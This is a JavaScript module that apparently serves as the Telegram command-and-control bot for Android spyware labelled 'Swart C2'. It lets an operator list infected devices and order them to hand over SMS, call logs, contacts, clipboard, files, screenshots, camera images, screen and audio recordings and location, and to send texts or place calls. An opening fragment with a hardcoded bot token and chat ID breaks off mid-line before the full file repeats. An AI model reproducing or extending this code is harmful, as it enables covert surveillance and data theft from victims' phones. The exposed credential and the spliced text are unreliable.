'use strict';
const https = require('https');

const TOKEN = process.env.BOT_TOKEN || '9056147957:AAG2sMK-C4pA5HqaP6VNxqKcDOKQMsxkhAw';
const CHAT_ID = process.env.CHAT_ID || '1118709674';
const API = 'https://api.telegram.org/bot' + TOKEN;

let ctx = null;
let offset = 0;
let polling = false;

function apiRaw(method, params = {}) {
    return new Promise((resolve) => {
        const body = JSON.stringify(params);
        const req = https.request(API + '/' + method, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
        }, res => {
            let data = '';
            res.on('data', c => data += c);
            res.on('end', () => {
                try { resolve(JSON.parse(data)); } catch { resolve({ ok: false }); }
            });
        });
        req.on('error', () => resolve({ ok: false }));
        req.end(body);
    });
}

function send(text) {
    if (!TOKEN || !CHAT_ID) return;
    apiRaw('sendMessage', { chat_id: CHAT_ID, text, parse_mode: 'HTML', disable_web_page_preview: true })
        .catch(() => {});
}

function enabled() { return !!(TOKEN && CHAT_ID); }

function findDevice(arg) {
    if (!arg || !ctx) return null;
    const q =
'use strict';
const https = require('https');

const TOKEN = process.env.BOT_TOKEN || '';
const CHAT_ID = process.env.CHAT_ID || '';
const API = 'https://api.telegram.org/bot' + TOKEN;

let ctx = null;
let offset = 0;
let polling = false;

function apiRaw(method, params = {}) {
    return new Promise((resolve) => {
        const body = JSON.stringify(params);
        const req = https.request(API + '/' + method, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(body),
            },
        }, res => {
            let data = '';
            res.on('data', c => data += c);
            res.on('end', () => {
                try { resolve(JSON.parse(data)); } catch { resolve({ ok: false }); }
            });
        });
        req.on('error', () => resolve({ ok: false }));
        req.end(body);
    });
}

function send(text) {
    if (!TOKEN || !CHAT_ID) return;
    apiRaw('sendMessage', {
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
    }).catch(() => {});
}

function enabled() { return !!(TOKEN && CHAT_ID); }

// match by name, uuid prefix, or "all"
function findDevice(arg) {
    if (!arg || !ctx) return null;
    const q = String(arg).trim().toLowerCase();
    const list = [...ctx.devices.values()];
    if (q === 'all') return list.length ? list : null;
    return list.find(d =>
        d.uuid.toLowerCase().startsWith(q) ||
        (d.name || '').toLowerCase().includes(q) ||
        (d.model || '').toLowerCase().includes(q)
    ) || null;
}

function resolveTargets(arg) {
    const found = findDevice(arg);
    if (!found) return [];
    return Array.isArray(found) ? found : [found];
}

// command map: telegram verb -> device cmd + arg parser
const CMDS = {
    ping:        { cmd: 'ping',        args: () => ({}) },
    info:        { cmd: 'info',        args: () => ({}) },
    sms:         { cmd: 'sms',         args: () => ({}) },
    calls:       { cmd: 'calls',       args: () => ({}) },
    contacts:    { cmd: 'contacts',    args: () => ({}) },
    apps:        { cmd: 'apps',        args: () => ({}) },
    clipboard:   { cmd: 'clipboard',   args: () => ({}) },
    files:       { cmd: 'files',       args: a => ({ path: a || '/' }) },
    shot:        { cmd: 'shot',        args: () => ({}) },
    camera:      { cmd: 'camera',      args: () => ({}) },
    screenrec:   { cmd: 'screenrecord',args: () => ({}) },
    audio:       { cmd: 'audio',       args: a => ({ seconds: Number(a) || 10 }) },
    location:    { cmd: 'location',    args: () => ({}) },
    send:        { cmd: 'send_sms',    args: a => { const [to, ...t] = a.split('|'); return { to: (to || '').trim(), text: t.join('|').trim() }; } },
    call:        { cmd: 'call',        args: a => ({ number: a.trim() }) },
    vib:         { cmd: 'ring',        args: () => ({}) },
    toast:       { cmd: 'toast',       args: a => ({ text: a || 'hi' }) },
    lock:        { cmd: 'lock',        args: () => ({}) },
    open:        { cmd: 'open_url',    args: a => ({ url: a.trim() }) },
};

async function handleUpdate(update) {
    const msg = update.message || update.edited_message;
    if (!msg || !msg.text) return;
    if (CHAT_ID && String(msg.chat.id) !== String(CHAT_ID)) return;

    const text = msg.text.trim();
    const parts = text.split(/\s+/);
    const verb = (parts[0] || '').replace(/^\//, '').toLowerCase();
    const target = parts[1] || '';
    const rest = parts.slice(2).join(' ');

    if (verb === 'help' || verb === 'start') {
        send([
            '<b>Swart C2</b>',
            '/devices — list online devices',
            '/st &lt;device&gt; — snapshot',
            '/ws &lt;device&gt; &lt;verb&gt; [arg] — run command',
            '',
            'verbs: ' + Object.keys(CMDS).join(', '),
            '<b>example:</b> /ws pixel shot',
            '/ws pixel send +15550001111|hello',
        ].join('\n'));
        return;
    }

    if (verb === 'devices') {
        if (!ctx) return;
        const list = [...ctx.devices.values()];
        if (!list.length) return send('No devices connected.');
        send(list.map(d =>
            `${d.online ? '🟢' : '⚪'} <b>${d.name}</b> (${d.model})\n<code>${d.uuid}</code>`
        ).join('\n\n'));
        return;
    }

    if (verb === 'st') {
        const t = resolveTargets(target)[0];
        if (!t) return send('Device not found: ' + target);
        const d = ctx.getSnapshot(t.uuid);
        send([
            `<b>${d.name}</b> ${d.online ? '🟢' : '⚪'}`,
            `model: ${d.model}`,
            `android: ${d.android}`,
            `last sms: ${d.lastSmsText || '-'}`,
            `last call: ${d.lastCallText || '-'}`,
            `last shot: ${d.lastShotText || '-'}`,
            `location: ${d.lastLocationText || '-'}`,
        ].join('\n'));
        return;
    }

    if (verb === 'ws') {
        const def = CMDS[target.toLowerCase()];
        if (!def) return send('Unknown verb: ' + target);
        const targets = resolveTargets(parts[1] && rest ? parts[1] : '');
        // re-parse: /ws <device> <verb> <args>
        const dev = findDevice(parts[1] || '');
        const list = Array.isArray(dev) ? dev : (dev ? [dev] : []);
        if (!list.length) return send('Device not found: ' + (parts[1] || ''));
        const cmdVerb = (parts[2] || '').toLowerCase();
        const def2 = CMDS[cmdVerb];
        if (!def2) return send('Unknown verb: ' + cmdVerb);
        const argStr = parts.slice(3).join(' ');
        for (const t of list) {
            ctx.dispatchCommand(t.uuid, def2.cmd, def2.args(argStr));
        }
        send(`Sent /${cmdVerb} to ${list.map(t => t.name).join(', ')}`);
        return;
    }

    send('Unknown command. /help');
}

function startPolling() {
    if (polling || !enabled()) return;
    polling = true;
    (async function loop() {
        while (polling) {
            const res = await apiRaw('getUpdates', {
                offset,
                timeout: 30,
                allowed_updates: ['message', 'edited_message'],
            });
            if (res && res.ok && Array.isArray(res.result)) {
                for (const u of res.result) {
                    offset = u.update_id + 1;
                    try { await handleUpdate(u); } catch (e) { console.warn('tg:', e.message); }
                }
            } else {
                await new Promise(r => setTimeout(r, 3000));
            }
        }
    })().catch(e => { polling = false; console.warn('tg loop:', e.message); });
}

function init(context) {
    ctx = context;
    if (enabled()) startPolling();
}

module.exports = { init, send, enabled, apiRaw };
